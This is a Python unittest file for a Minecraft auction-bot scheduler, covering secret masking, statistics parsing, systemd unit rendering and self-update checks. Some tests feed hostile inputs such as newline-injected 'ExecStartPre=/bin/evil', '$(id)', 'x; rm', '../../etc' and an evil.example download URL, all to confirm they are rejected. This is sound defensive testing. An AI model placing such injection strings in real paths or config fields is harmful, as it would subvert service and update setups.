        quiet = build_payload(messages.online(messages.Context(), startup=1, next_restart_at=None), target)
        self.assertEqual(quiet["allowed_mentions"], {"parse": []})
        self.assertEqual(quiet["content"], "")
        loud = build_payload(messages.crash_loop(messages.Context(), failures=5, retry_every=5), target)
        self.assertEqual(loud["content"], "<@123456789012345678>")
        self.assertEqual(loud["allowed_mentions"], {"parse": [], "users": ["123456789012345678"]})

    def test_context_ignores_strange_names(self):
        ctx = messages.Context("h", ["../../etc", "Notch", "x" * 40], "")
        self.assertEqual(ctx.igns, ["Notch"])
        self.assertEqual(ctx.head, "https://mc-heads.net/head/Notch")
        self.assertIn("(address unavailable)", messages.dashboard(ctx, url="https://evil.io/@everyone", temporary=False).embed["description"])


class SecretHandlingTests(unittest.TestCase):
    HOOK = "https://discord.com/api/webhooks/123456789012345678/SECRETtokenSECRETtoken"

    def test_mask_and_redact(self):
        self.assertNotIn("SECRET", fsutil.mask_webhook(self.HOOK))
        self.assertIn("123456", fsutil.mask_webhook(self.HOOK))
        text = fsutil.redact("posting to %s failed, session abcdefgh-1234" % self.HOOK, ("abcdefgh-1234",))
        self.assertNotIn("SECRET", text)
        self.assertNotIn("abcdefgh-1234", text)
        self.assertEqual(fsutil.redact("x", ("",)), "x")

    def test_config_masking_roundtrip(self):
        original = {"igns": ["Notch", "T" * 300], "webhook": [self.HOOK, ""], "sendAllFlips": self.HOOK,
                    "session": "sess-1234-5678", "delay": 250}
        shown = webapp.mask_config(original)
        dumped = json.dumps(shown)
        for secret in ("SECRET", "sess-1234", "T" * 30):
            self.assertNotIn(secret, dumped)
        self.assertEqual(shown["igns"][0], "Notch")
        shown["delay"] = 300
        self.assertEqual(webapp.unmask_config(shown, original), dict(original, delay=300))
        shown["session"] = "new-session-9999"
        shown["webhook"] = []
        restored = webapp.unmask_config(shown, original)
        self.assertEqual(restored["session"], "new-session-9999")
        self.assertEqual(restored["webhook"], [])
        # A placeholder with nothing behind it must not survive as a literal value.
        self.assertEqual(webapp.unmask_config({"session": webapp.HIDDEN, "igns": [webapp.HIDDEN]}, {}), {"session": "", "igns": []})

    def test_passwords(self):
        stored = webapp.hash_password("correct horse battery", rounds=2000)
        self.assertTrue(webapp.verify_password("correct horse battery", stored))
        self.assertFalse(webapp.verify_password("wrong", stored))
        for garbage in ["", "plain", "pbkdf2_sha256$x$y$z", "pbkdf2_sha256$1$AAAA$AAAA", "md5$1000$AAAA$AAAA"]:
            self.assertFalse(webapp.verify_password("x", garbage))
        first, second = webapp.generate_password(), webapp.generate_password()
        self.assertNotEqual(first, second)
        self.assertRegex(first, r"^[a-z2-9]{5}(-[a-z2-9]{5}){3}$")
        with self.assertRaises(ValueError):
            webapp.check_new_password("short")


class StatsTests(unittest.TestCase):
    def setUp(self):
        self.home = support.make_home("units")

    def tearDown(self):
        support.cleanup(self.home)

    def test_counts_purchases_and_sales(self):
        book = stats.Stats(self.home / "stats.json")
        self.assertEqual(book.feed("You purchased ◆ Ice Rune I for 1,250,000 coins!", ["Notch"]), "bought")
        self.assertEqual(book.feed("[Auction] Steve bought Hyperion for 900,000,000 coins CLICK", ["Notch"]), "sold")
        self.assertEqual(book.feed("[TPM] Auction bought in 37ms", ["Notch"]), "speed")
        snap = book.snapshot()
        self.assertEqual(snap["today"], {"bought": 1, "spent": 1250000, "sold": 1, "earned": 900000000})
        self.assertEqual(snap["buy_speed"], 37)
        self.assertEqual(snap["recent"][0]["item"], "Hyperion")
        self.assertEqual(len(snap["days"]), 14)
        book.save(force=True)
        again = stats.Stats(self.home / "stats.json")
        self.assertEqual(again.total["bought"], 1)
        self.assertEqual(again.session["bought"], 0)

    def test_flip_details_join_the_chat_line(self):
        book = stats.Stats(self.home / "stats.json")
        first, second = "a" * 32, "b" * 32
        # TPM prints the details just before the chat line ...
        self.assertTrue(book.feed_flip("[TPM] Flip bought tag=HYPERION auction=%s price=900 target=1200 profit=250" % first))
        self.assertEqual(book.feed("You purchased Hyperion for 900 coins!", ["Notch"]), "bought")
        self.assertEqual({key: book.recent[-1].get(key) for key in ("item", "price", "tag", "auction", "target", "profit")},
                         {"item": "Hyperion", "price": 900, "tag": "HYPERION", "auction": first, "target": 1200, "profit": 250})
        # ... but the other order works as well
        self.assertEqual(book.feed("[Auction] Steve bought Hyperion for 1,200 coins CLICK", ["Notch"]), "sold")
        self.assertTrue(book.feed_flip("[TPM] Flip sold tag=HYPERION auction=%s price=1200 profit=-50" % second))
        self.assertEqual((book.recent[-1]["kind"], book.recent[-1]["auction"], book.recent[-1]["profit"]), ("sold", second, -50))
        # details of another flip are not put on this one
        self.assertEqual(book.feed("You purchased Stick for 5 coins!", ["Notch"]), "bought")
        self.assertTrue(book.feed_flip("[TPM] Flip bought tag=TERMINATOR auction=%s price=777" % first))
        self.assertNotIn("tag", book.recent[-1])
        self.assertEqual(book.feed("You purchased Terminator for 777 coins!", ["Notch"]), "bought")
        self.assertEqual(book.recent[-1]["tag"], "TERMINATOR")
        # and they survive a restart, checked again on the way in
        book.save(force=True)
        again = stats.Stats(self.home / "stats.json")
        self.assertEqual([entry.get("tag") for entry in again.recent], ["HYPERION", "HYPERION", None, "TERMINATOR"])
        self.assertEqual(again.snapshot()["recent"][0]["auction"], first)

    def test_what_a_sale_really_earned(self):
        book = stats.Stats(self.home / "stats.json")
        auction = "d" * 32
        # the details first, then the chat line (the order TPM prints them in)
        self.assertTrue(book.feed_flip("[TPM] Flip sold tag=HYPERION auction=%s price=1200 paid=900 real=264 held=5400 cuts=1 finder=SNIPER" % auction))
        self.assertEqual(book.profit, {})                                  # nothing is booked before the sale is known
        self.assertEqual(book.feed("[Auction] Steve bought Hyperion for 1,200 coins CLICK", ["Notch"]), "sold")
        entry = book.recent[-1]
        self.assertEqual({key: entry[key] for key in ("paid", "real", "held", "cuts", "finder")},
                         {"paid": 900, "real": 264, "held": 5400, "cuts": 1, "finder": "SNIPER"})
        # the other order, a loss, and another finder
        book.feed("[Auction] Alex bought Terminator for 5,000 coins CLICK", ["Notch"])
        self.assertTrue(book.feed_flip("[TPM] Flip sold tag=TERMINATOR price=5000 paid=6000 real=-1050 held=600 finder=USER"))
        # a sale whose cost is not known is shown but not booked
        book.feed("[Auction] Alex bought Stick for 77 coins CLICK", ["Notch"])
        self.assertTrue(book.feed_flip("[TPM] Flip sold tag=STICK price=77 profit=5"))
        # details that arrive twice are not booked twice
        self.assertTrue(book.feed_flip("[TPM] Flip sold tag=TERMINATOR price=5000 paid=6000 real=-1050 held=600 finder=USER"))
        today = time.strftime("%Y-%m-%d")
        self.assertEqual(book.profit, {today: {"SNIPER": {"sold": 1, "profit": 264, "held": 5400},
                                               "USER": {"sold": 1, "profit": -1050, "held": 600}}})
        view = book.profit_view()
        self.assertEqual((view["today"], view["week"], view["month"]),
                         ({"sold": 2, "profit": -786}, {"sold": 2, "profit": -786}, {"sold": 2, "profit": -786}))
        self.assertEqual(view["finders"], [{"finder": "SNIPER", "sold": 1, "profit": 264, "held": 5400},
                                           {"finder": "USER", "sold": 1, "profit": -1050, "held": 600}])
        snap = book.snapshot()
        self.assertEqual((snap["days"][-1]["profit"], snap["days"][-1]["joined"], snap["days"][-1]["sold"]), (-786, 2, 3))
        self.assertEqual((snap["days"][0]["profit"], snap["days"][0]["joined"]), (0, 0))
        self.assertEqual(snap["profit"]["today"], {"sold": 2, "profit": -786})
        # it survives a restart; the day before yesterday is in the week but not in today
        book.save(force=True)
        again = stats.Stats(self.home / "stats.json")
        self.assertEqual(again.profit, book.profit)
        self.assertEqual(again.recent[-2]["real"], -1050)
        later = again.profit_view(time.time() + 2 * 86400)
        self.assertEqual((later["today"], later["week"]), ({"sold": 0, "profit": 0}, {"sold": 2, "profit": -786}))
        self.assertEqual(again.profit_view(time.time() + 40 * 86400)["month"], {"sold": 0, "profit": 0})

    def test_a_sale_while_the_bot_was_away(self):
        book = stats.Stats()
        # no chat line exists for it: TPM's line is the sale
        self.assertTrue(book.feed_flip("[TPM] Flip collected name=Heroic%20Hyperion%20%E2%9C%AA%20%28x%29 tag=HYPERION price=1200 paid=900 real=264 held=86400 finder=SNIPER"))
        entry = book.recent[-1]
        self.assertEqual((entry["kind"], entry["item"], entry["price"], entry["real"], entry["tag"]),
                         ("sold", "Heroic Hyperion \u272a (x)", 1200, 264, "HYPERION"))
        self.assertEqual((book.total["sold"], book.total["earned"]), (1, 1200))
        self.assertEqual(book.profit_view()["today"], {"sold": 1, "profit": 264})
        # without a name the tag stands in; without a price it is not a sale
        self.assertTrue(book.feed_flip("[TPM] Flip collected tag=TERMINATOR price=5000"))
        self.assertEqual(book.recent[-1]["item"], "TERMINATOR")
        self.assertTrue(book.feed_flip("[TPM] Flip collected name=x tag=TERMINATOR"))
        self.assertTrue(book.feed_flip("[TPM] Flip collected name=x price=99999999999999999999"))
        self.assertEqual(book.total["sold"], 2)
        # a name is text, whatever it was encoded from
        self.assertTrue(book.feed_flip("[TPM] Flip collected name=%3Cb%3Ebold%00%1B%5B2J%0A" + "A" * 150 + " price=5"))
        name = book.recent[-1]["item"]
        self.assertEqual(len(name), 80)
        self.assertTrue(name.startswith("<b>bold[2JAAA"), name)
        self.assertNotRegex(name, r"[\x00-\x1f]")
        # chat cannot fake one
        for line in ["[Chat] evil: [TPM] Flip collected name=x price=5", "Bob: [TPM] Flip collected name=x price=5"]:
            self.assertFalse(book.feed_flip(line))
        self.assertEqual(book.total["sold"], 3)

    def test_days_are_days_when_the_clocks_change(self):
        """Stepping back by 86400 seconds names a day twice in autumn and leaves one out in spring."""
        before = os.environ.get("TZ")
        os.environ["TZ"] = "Europe/Berlin"
        time.tzset()
        try:
            autumn = time.mktime((2026, 10, 28, 23, 30, 0, 0, 0, -1))        # three days after a day of 25 hours
            self.assertEqual(stats.days_back(autumn, 7), ["2026-10-28", "2026-10-27", "2026-10-26", "2026-10-25", "2026-10-24", "2026-10-23", "2026-10-22"])
            spring = time.mktime((2026, 4, 1, 0, 30, 0, 0, 0, -1))           # three days after a day of 23 hours
            self.assertEqual(stats.days_back(spring, 7), ["2026-04-01", "2026-03-31", "2026-03-30", "2026-03-29", "2026-03-28", "2026-03-27", "2026-03-26"])
            # what was earned on each of the seven days is counted once, and what was earned before is not
            counted = stats.Stats()
            for day in stats.days_back(autumn, 9):
                counted.profit[day] = {"SNIPER": {"sold": 1, "profit": 1_000_000, "held": 60}}
            self.assertEqual(counted.profit_view(autumn)["week"], {"sold": 7, "profit": 7_000_000})
            counted.profit = {"2026-03-29": {"SNIPER": {"sold": 1, "profit": 50_000_000, "held": 60}}}
            self.assertEqual(counted.profit_view(spring)["week"], {"sold": 1, "profit": 50_000_000})
        finally:
            if before is None:
                os.environ.pop("TZ", None)
            else:
                os.environ["TZ"] = before
            time.tzset()

    def test_a_statistics_file_that_holds_anything_never_stops_the_start(self):
        path = self.home / "stats.json"
        for content in [
            '{"days": {"2026-12-06": {"bought": Infinity, "spent": -Infinity, "sold": NaN, "earned": "lots"}}, "total": {"bought": 1e400}}',
            '{"profit": {"2026-12-06": {"SNIPER": {"sold": Infinity, "profit": -Infinity, "held": NaN}}}}',
            '{"recent": [{"kind": "bought", "t": "yesterday", "price": Infinity, "item": 5, "who": []}, {"kind": "sold", "t": Infinity}, "junk", {"kind": "bought", "t": NaN}]}',
            '{"speeds": "fast", "session": 5, "cofl": [1, 2], "recent": {"not": "a list"}, "days": []}',
            "[" * 50000, "", "null", '{"days": {"2026-12-06": 5}}',
        ]:
            path.write_text(content)
            book = stats.Stats(path)                                        # does not raise
            json.dumps(book.snapshot(), allow_nan=False)                    # and what it then says can be sent to a browser
        path.write_text('{"days": {"2026-12-06": {"bought": Infinity, "spent": -5, "sold": 3, "earned": 1e30}}}')
        self.assertEqual(stats.Stats(path).days["2026-12-06"], {"bought": 10 ** 16, "spent": 0, "sold": 3, "earned": 10 ** 16})

    def test_profit_file_is_checked_on_the_way_in(self):
        path = self.home / "stats.json"
        path.write_text(json.dumps({"profit": {
            "2026-12-04": {"SNIPER": {"sold": 2, "profit": -500, "held": 60}, "two words": {"sold": 9, "profit": 9, "held": 9},
                           "USER": "text", "AI": {"sold": "x", "profit": float("1e30"), "held": -5}},
            "yesterday": {"SNIPER": {"sold": 1, "profit": 1, "held": 1}}, "2026-12-05": "text"}}))
        book = stats.Stats(path)
        self.assertEqual(book.profit, {"2026-12-04": {"SNIPER": {"sold": 2, "profit": -500, "held": 60},
                                                      "AI": {"sold": 0, "profit": 10 ** 16, "held": 0}}})
        json.dumps(book.snapshot(), allow_nan=False)

    def test_flip_details_are_checked(self):
        book = stats.Stats()
        book.feed("You purchased Hyperion for 900 coins!", ["Notch"])
        # the line is TPM's (it is kept out of the console) but nothing unchecked gets through
        for line in ["[TPM] Flip bought tag=hyperion auction=xyz price=900",
                     "[TPM] Flip bought tag=%s price=900" % ("A" * 61),
                     "[TPM] Flip bought auction=%s price=900" % ("A" * 32),
                     "[TPM] Flip bought target=12a profit=1e9 price=900"]:
            book.feed_flip(line)
            self.assertEqual(sorted(book.recent[-1]), ["item", "kind", "price", "t", "who"], line)
        # only TPM's own line counts: chat can never start with [TPM]
        for line in ["[Chat] evil: [TPM] Flip bought tag=HYPERION price=900", "Bob: [TPM] Flip bought tag=HYPERION price=900",
                     "[TPM] Flip stolen tag=HYPERION", "[TPM] Flip bought", "[TPM] Flip bought tag=HYPERION <b>", "[TPM] Flipping"]:
            self.assertFalse(book.feed_flip(line), line)
        self.assertNotIn("tag", book.recent[-1])
        # a saved file that was tampered with is cleaned on the way in
        self.assertEqual(stats._flip_details({"tag": "<script>", "auction": 5, "target": True, "profit": float("inf")}), {})
        self.assertEqual(stats._flip_details({"tag": "PET_ENDER_DRAGON", "auction": "c" * 32, "target": 10.0, "profit": "-3"}),
                         {"tag": "PET_ENDER_DRAGON", "auction": "c" * 32, "target": 10, "profit": -3})

    def test_chat_cannot_inflate_stats(self):
        book = stats.Stats()
        for line in ["Bob: You purchased Hyperion for 1 coins!", "[MVP+] Bob: [Auction] a bought b for 5 coins CLICK",
                     "You purchased x for 99999999999999999999999 coins!", "You purchased x for 1,2a coins!"]:
            self.assertIsNone(book.feed(line, ["Notch"]), line)
        self.assertEqual(book.total["bought"], 0)

    def test_account_prefix_only_for_known_accounts(self):
        book = stats.Stats()
        self.assertEqual(book.feed("Notch: You purchased x for 5 coins!", ["Notch", "jeb_"]), "bought")
        self.assertIsNone(book.feed("Bob: You purchased x for 5 coins!", ["Notch", "jeb_"]))
        self.assertEqual(book.recent[-1]["who"], "Notch")

    def test_coflnet_facts(self):
        book = stats.Stats()
        book.feed("[TPM] Started cofl connection!")
        book.feed("[Coflnet]: You have PREMIUM PLUS until 2027-01-01 12:00")
        self.assertEqual((book.cofl["connected"], book.cofl["tier"], book.cofl["until"]), (True, "Premium Plus", "2027-01-01 12:00"))
        book.feed("[Chat] troll: You have PREMIUM until never")
        self.assertEqual(book.cofl["tier"], "Premium Plus")
        book.feed("[Coflnet]: You use the FREE version of the flip finder")
        self.assertEqual(book.cofl["tier"], "Free")

    def test_coflnet_sign_in_state(self):
        book = stats.Stats()
        self.assertTrue(book.set_cofl_login("Notch", "https://sky.coflnet.com/authmod?mcid=Notch&conId=1"))
        self.assertFalse(book.set_cofl_login("Notch", "https://sky.coflnet.com/authmod?mcid=Notch&conId=1"))  # Coflnet repeating it
        self.assertTrue(book.set_cofl_login("Notch", "https://sky.coflnet.com/authmod?mcid=Notch&conId=2"))   # a newer link replaces it
        self.assertTrue(book.set_cofl_login("jeb_", "https://sky.coflnet.com/authmod?mcid=jeb_&conId=3"))
        snapshot = book.snapshot()["cofl"]
        self.assertEqual([(entry["ign"], entry["url"][-1]) for entry in snapshot["logins"]], [("Notch", "2"), ("jeb_", "3")])
        self.assertIs(snapshot["linked"], False)
        book.set_cofl_signed_in("Notch")
        self.assertEqual([entry["ign"] for entry in book.cofl["logins"]], ["jeb_"])
        self.assertIs(book.cofl["linked"], False)                          # jeb_ still has to sign in
        book.set_cofl_signed_in("jeb_")
        self.assertIs(book.cofl["linked"], True)
        book.set_cofl_verify("Notch", "297")
        self.assertEqual(book.snapshot()["cofl"]["verify"]["amount"], "297")
        book.feed("[Chat] troll: you are now verified")                    # not Coflnet's own line
        self.assertIsNotNone(book.cofl["verify"])
        book.feed("[Coflnet]: You are not verified yet. Please follow the instructions above")
        self.assertIsNotNone(book.cofl["verify"])
        book.feed("[Coflnet]: You successfully verified your account")
        self.assertIsNone(book.cofl["verify"])
        # Coflnet's answer to "/cofl verify" for an account it knows
        book.set_cofl_verify("Notch", "297")
        book.feed("[MVP+] troll: You are verified. You can chat with /fc <message>")
        book.feed("You are not verified yet.")
        self.assertIsNotNone(book.cofl["verify"])
        book.feed("You are verified. You can chat with /fc <message>")
        self.assertIsNone(book.cofl["verify"])
        book.set_cofl_login("Notch", "https://sky.coflnet.com/authmod?mcid=Notch&conId=4")
        book.feed("[TPM] Cofl connection stopped. Auto reconnecting")      # the link dies with the connection
        self.assertEqual(book.cofl["logins"], [])
        book.set_cofl_verify("Notch", "1")
        book.reset_run()
        self.assertEqual((book.cofl["logins"], book.cofl["verify"], book.cofl["linked"]), ([], None, None))

    def test_corrupt_file_is_ignored(self):
        (self.home / "stats.json").write_text('{"days": {"../x": 1, "2026-01-01": {"bought": "many"}}, "recent": [3]}')
        book = stats.Stats(self.home / "stats.json")
        self.assertEqual(book.days, {"2026-01-01": {"bought": 0, "spent": 0, "sold": 0, "earned": 0}})


class ServiceUnitTests(unittest.TestCase):
    COMMAND = ["/usr/bin/python3.11", "-I", "/opt/nijasc-tpm/app/nijasc-tpm"]

    def test_system_unit(self):
        unit = service.render_unit(service.SYSTEM, home=Path("/var/lib/nijasc-tpm"), command=self.COMMAND,
                                   user="nijasc-tpm", group="nijasc-tpm", systemd=252)
        for line in ["User=nijasc-tpm", "Type=notify", "KillMode=mixed", "ProtectSystem=strict", "NoNewPrivileges=yes",
                     "ReadWritePaths=/var/lib/nijasc-tpm", "ProtectHome=yes", "WantedBy=multi-user.target",
                     "ExecStart=/usr/bin/python3.11 -I /opt/nijasc-tpm/app/nijasc-tpm run", "ProtectClock=yes",
                     "Environment=NIJASC_TPM_HOME=/var/lib/nijasc-tpm", "CapabilityBoundingSet="]:
            self.assertIn(line, unit.splitlines(), line)
        self.assertNotIn("MemoryDenyWriteExecute", unit)       # would break Node's JIT
        self.assertNotIn("SystemCallFilter", unit)

    def test_old_systemd_gets_only_what_it_knows(self):
        unit = service.render_unit(service.SYSTEM, home=Path("/var/lib/nijasc-tpm"), command=self.COMMAND,
                                   user="nijasc-tpm", group="nijasc-tpm", systemd=239)   # AlmaLinux 8
        for newer in ("ProtectClock", "ProtectKernelLogs", "ProtectHostname", "RestrictSUIDSGID"):
            self.assertNotIn(newer, unit)
        self.assertIn("ProtectSystem=strict", unit)

    def test_home_under_home_keeps_access(self):
        unit = service.render_unit(service.SYSTEM, home=Path("/home/bob/nijasc-tpm"), command=self.COMMAND,
                                   user="bob", group="bob", systemd=252)
        self.assertNotIn("ProtectHome", unit)

    def test_user_unit(self):
        unit = service.render_unit(service.USER, home=Path("/home/bob/nijasc-tpm"), command=self.COMMAND)
        self.assertIn("WantedBy=default.target", unit)
        self.assertNotIn("User=", unit)
        self.assertNotIn("ProtectSystem", unit)

    def test_injection_is_refused(self):
        for home in ["/var/lib/x\nExecStartPre=/bin/evil", "/var/lib/a b", "/var/lib/%h", "/var/lib/$(id)", "/var/lib/x;y", "relative/path"]:
            with self.assertRaises(service.ServiceError, msg=home):
                service.render_unit(service.SYSTEM, home=Path(home), command=self.COMMAND, user="u", group="u")
        for user in ["root\nX=1", "a b", "", "-x", "A"]:
            with self.assertRaises(service.ServiceError, msg=user):
                service.render_unit(service.SYSTEM, home=Path("/var/lib/x"), command=self.COMMAND, user=user, group="g")
        with self.assertRaises(service.ServiceError):
            service.render_unit(service.USER, home=Path("/x"), command=["/usr/bin/python3", "-I", "/opt/a;b"])


class UpdateHelperUnitTests(unittest.TestCase):
    COMMAND = ["/usr/bin/python3.11", "-I", "/opt/nijasc-tpm/app/nijasc-tpm"]

    def test_units(self):
        path_unit, service_unit = service.render_update_units(home=Path("/var/lib/nijasc-tpm"), command=self.COMMAND)
        self.assertIn("PathExists=/var/lib/nijasc-tpm/.nijasc-tpm/update-request", path_unit.splitlines())
        self.assertIn("Unit=nijasc-tpm-update.service", path_unit.splitlines())
        self.assertIn("WantedBy=multi-user.target", path_unit.splitlines())
        lines = service_unit.splitlines()
        self.assertIn("Type=oneshot", lines)
        self.assertIn("ExecStart=/usr/bin/python3.11 -I /opt/nijasc-tpm/app/nijasc-tpm self-update", lines)
        self.assertIn("Environment=NIJASC_TPM_HOME=/var/lib/nijasc-tpm", lines)
        # Root runs it, and nothing the bot's user controls may reach the command line.
        self.assertNotIn("User=", service_unit)
        self.assertEqual([line for line in lines if line.startswith("ExecStart=")][0].count(" "), 3)

    def test_injection_is_refused(self):
        for home in ["/var/lib/x\nExecStartPre=/bin/evil", "/var/lib/a b", "/var/lib/%h", "relative"]:
            with self.assertRaises(service.ServiceError, msg=home):
                service.render_update_units(home=Path(home), command=self.COMMAND)
        with self.assertRaises(service.ServiceError):
            service.render_update_units(home=Path("/x"), command=["/usr/bin/python3", "-I", "/opt/a;b"])


class SelfUpdateUnitTests(unittest.TestCase):
    PREFIX = "https://github.com/nijasc/TPM-Scheduler/releases/download/"

    def release(self, version, **changes):
        item = {"tag_name": "v" + version, "body": "### Features\n\n* thing %s" % version, "draft": False,
                "prerelease": False, "published_at": "2026-12-05T10:00:00Z",
                "html_url": "https://github.com/nijasc/TPM-Scheduler/releases/tag/v" + version,
                "assets": [{"name": "nijasc-tpm.tar.gz", "size": 1000, "digest": "sha256:" + "ab" * 32,
                            "browser_download_url": self.PREFIX + "v%s/nijasc-tpm.tar.gz" % version}]}
        item.update(changes)
        return item

    def parse(self, items):
        with support.env(NIJASC_TPM_SELF_API=None):
            return selfupdate._parse(items)

    def test_release_notes_become_plain_text(self):
        sections = selfupdate.parse_notes(support.NOTES)
        self.assertEqual([section["title"] for section in sections], ["Features", "Bug Fixes"])
        self.assertEqual(sections[0]["items"], ["dashboard: tunnel settings in the browser", "one-click update (#12)"])
        self.assertEqual(sections[1]["items"], ["stop when Hypixel wants a newer Minecraft version"])
        self.assertEqual(selfupdate.parse_notes("just a sentence\n- and a point"),
                         [{"title": "Changes", "items": ["just a sentence", "and a point"]}])
        self.assertEqual(selfupdate.parse_notes(""), [])
        huge = selfupdate.parse_notes("### T\n" + "* x\n" * 500 + "### Empty\n")
        self.assertEqual((len(huge), len(huge[0]["items"])), (1, 50))

    def test_only_well_formed_published_releases_count(self):
        found = self.parse([
            self.release("2.2.0", draft=True), self.release("2.3.0", prerelease=True),
            self.release("2.1.0"), self.release("2.0.5"), {"tag_name": "nightly"}, "junk", self.release("../etc"),
        ])
        self.assertEqual([release.version for release in found], ["2.1.0", "2.0.5"])
        self.assertEqual(found[0].asset.sha256, "ab" * 32)
        self.assertEqual(found[0].date, "2026-12-05")
        with self.assertRaises(updater.UpdateError):
            self.parse({"message": "rate limited"})

    def test_a_release_is_installable_only_with_a_checksum_from_our_repository(self):
        no_digest = self.release("2.1.0")
        del no_digest["assets"][0]["digest"]
        elsewhere = self.release("2.2.0")
        elsewhere["assets"][0]["browser_download_url"] = "https://evil.example/nijasc-tpm.tar.gz"
        other_name = self.release("2.3.0")
        other_name["assets"][0]["name"] = "something-else.tar.gz"
        page = self.release("2.4.0", html_url="https://evil.example/phish")
        found = self.parse([no_digest, elsewhere, other_name, page])
        self.assertEqual([(release.version, release.asset is None) for release in found],
                         [("2.4.0", False), ("2.3.0", True), ("2.2.0", True), ("2.1.0", True)])
        self.assertEqual(found[0].page, "https://github.com/nijasc/TPM-Scheduler/releases")

    def test_what_is_offered(self):
        found = self.parse([self.release("2.2.0", assets=[]), self.release("2.1.0"), self.release("2.0.1"),
                            self.release("2.0.0"), self.release("1.9.0")])
        info = selfupdate.Info(found, "2.0.0")
        self.assertTrue(info.available)
        self.assertEqual(info.latest, "2.1.0")                     # 2.2.0 has nothing verifiable to install
        self.assertEqual([entry["version"] for entry in info.changelog()], ["2.1.0", "2.0.1"])
        self.assertEqual(info.changelog()[0]["sections"], [{"title": "Features", "items": ["thing 2.1.0"]}])
        self.assertEqual([entry["version"] for entry in info.changelog(since="1.9.0", upto="2.0.1")], ["2.0.1", "2.0.0"])
        current = selfupdate.Info(found, "2.1.0")
        self.assertFalse(current.available)
        self.assertEqual((current.latest, current.changelog()), ("", []))
        self.assertFalse(selfupdate.Info(found, "3.0.0").available)
        self.assertFalse(selfupdate.Info([], "2.0.0").available)

    def test_version_order(self):
        self.assertTrue(selfupdate.is_newer("2.10.0", "2.9.9"))
        self.assertFalse(selfupdate.is_newer("2.0.0", "2.0.0"))
        self.assertFalse(selfupdate.is_newer("garbage", "2.0.0"))

    def test_result_file_is_validated(self):
        home = support.make_home("su")
        self.addCleanup(support.cleanup, home)
        paths = support.configure(home)
        self.assertIsNone(selfupdate.read_result(paths))
        selfupdate.write_result(paths, ok=True, old="2.0.0", new="2.1.0")
        result = selfupdate.read_result(paths)
        self.assertEqual((result["ok"], result["from"], result["to"]), (True, "2.0.0", "2.1.0"))
        self.assertEqual(os.stat(paths.update_result).st_mode & 0o777, 0o600)
        for junk in ['{"ok": "yes"}', '{"ok": true, "from": "x; rm", "to": "2.1.0", "at": 1}', "[]", "nonsense",
                     '{"ok": true, "from": "2.0.0", "to": "2.1.0", "at": "now"}']:
            paths.update_result.write_text(junk)
            self.assertIsNone(selfupdate.read_result(paths), junk)
        selfupdate.make_request(paths)
        self.assertTrue(selfupdate.take_request(paths))
        self.assertFalse(selfupdate.take_request(paths))
        self.assertFalse(paths.update_request.exists())

    def test_checks_are_off_in_the_test_suite_unless_a_fake_github_is_given(self):
        with support.env(NIJASC_TPM_SELF_API=None):
            with self.assertRaises(updater.UpdateError):
                selfupdate.fetch(None, force=True)

    def test_this_checkout_is_not_self_updating(self):
        with support.env(NIJASC_TPM_SELF_MODE=None):
            self.assertEqual(selfupdate.mode(), selfupdate.CHECKOUT)
        self.assertIn("git pull", selfupdate.how_to(selfupdate.CHECKOUT))


class ReleaseToolingTests(unittest.TestCase):
    """release-please, the version files it keeps in step, and the commit message check."""

    def test_every_version_file_says_the_same(self):
        from nijasc_tpm import __version__

        self.assertEqual((support.REPO / "version.txt").read_text().strip(), __version__)
        self.assertEqual(json.loads((support.REPO / ".release-please-manifest.json").read_text()), {".": __version__})
        line = [line for line in (support.REPO / "nijasc_tpm" / "__init__.py").read_text().splitlines()
                if line.startswith("__version__")][0]
        self.assertIn("x-release-please-version", line)                 # what lets release-please bump it
        config = json.loads((support.REPO / "release-please-config.json").read_text())
        package = config["packages"]["."]
        self.assertEqual((package["release-type"], package["include-component-in-tag"]), ("simple", False))
        self.assertIn("nijasc_tpm/__init__.py", package["extra-files"])
        self.assertRegex(config["bootstrap-sha"], r"^[0-9a-f]{40}$")
        self.assertTrue(selfupdate._VERSION.match(__version__))

    def test_release_archive_is_what_the_installer_unpacks(self):
        workflow = (support.REPO / ".github" / "workflows" / "release.yml").read_text()
        installer = (support.REPO / "install.sh").read_text()
        names = ("nijasc_tpm",) + support.PROGRAM_FILES
        self.assertIn("KEEP = (%s)" % ", ".join('"%s"' % name for name in names), installer)
        self.assertIn("            " + " ".join(names) + "\n", workflow)
        self.assertIn(selfupdate.ASSET, workflow)
        self.assertIn('ASSET = "%s"' % selfupdate.ASSET, installer)

    def test_commit_messages(self):
        import importlib.util

        spec = importlib.util.spec_from_file_location("check_commit", str(support.REPO / "tools" / "check_commit.py"))
        check = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(check)
        for good in ["fix: stop restarting when Hypixel wants a newer Minecraft",
                     "feat(dashboard): tunnel settings in the browser\n\nLonger text.\n\nBREAKING CHANGE: no",
                     "feat!: drop Python 3.8", "chore(main): release 2.1.0", "docs: explain updates",
                     "Merge branch 'main' into x", 'Revert "feat: thing"', "fixup! feat: thing",
                     "# a comment first\nfix: real subject\n# Please enter the commit message",
                     "fix: subject\n\nbody\n# ------------------------ >8 ------------------------\ndiff --git a b"]:
            self.assertEqual(check.problems(good), [], good)
        for bad, why in [("Fixed typo in ascii", "type: subject"), ("Optimized", "type: subject"),
                         ("Feat: capital type", "lower case"), ("feature: unknown", "unknown type"),
                         ("fix: ends with a full stop.", "full stop"), ("fix:no space", "type: subject"),
                         ("fix: " + "x" * 120, "characters"), ("fix: subject\nno blank line", "second line"),
                         ("", "empty"), ("# only a comment", "empty"), ("fix(): empty scope", "type: subject")]:
            found = check.problems(bad)
            self.assertTrue(found and why in " ".join(found), (bad, found))

    def test_workflows_hang_together(self):
        # No YAML library here: check what a slip of the hand usually breaks.
        import re

        files = sorted((support.REPO / ".github").rglob("*.yml"))
        self.assertEqual([path.name for path in files], ["action.yml", "ci.yml", "release.yml"])
        for path in files:
            text = path.read_text()
            self.assertNotIn("\t", text, path.name)
            self.assertEqual(text.count("${{"), text.count("}}"), path.name)
            for used in re.findall(r"uses: (\S+)", text):
                if used.startswith("./"):
                    self.assertTrue((support.REPO / used / "action.yml").is_file(), used)
                else:
                    self.assertRegex(used, r"^[\w.-]+/[\w.-]+@v\d+$", used)      # a released major version
        release = (support.REPO / ".github" / "workflows" / "release.yml").read_text()
        for needed in ["contents: write", "pull-requests: write", "googleapis/release-please-action@v5",
                       "steps.release.outputs.release_created", "uses: ./.github/actions/build-tpm"]:
            self.assertIn(needed, release, needed)
        # TPM is attached after the scheduler's archive, so a failed TPM build cannot hold that back.
        self.assertLess(release.index("nijasc-tpm.tar.gz --clobber"), release.index("TPM-rewrite-linux --clobber"))
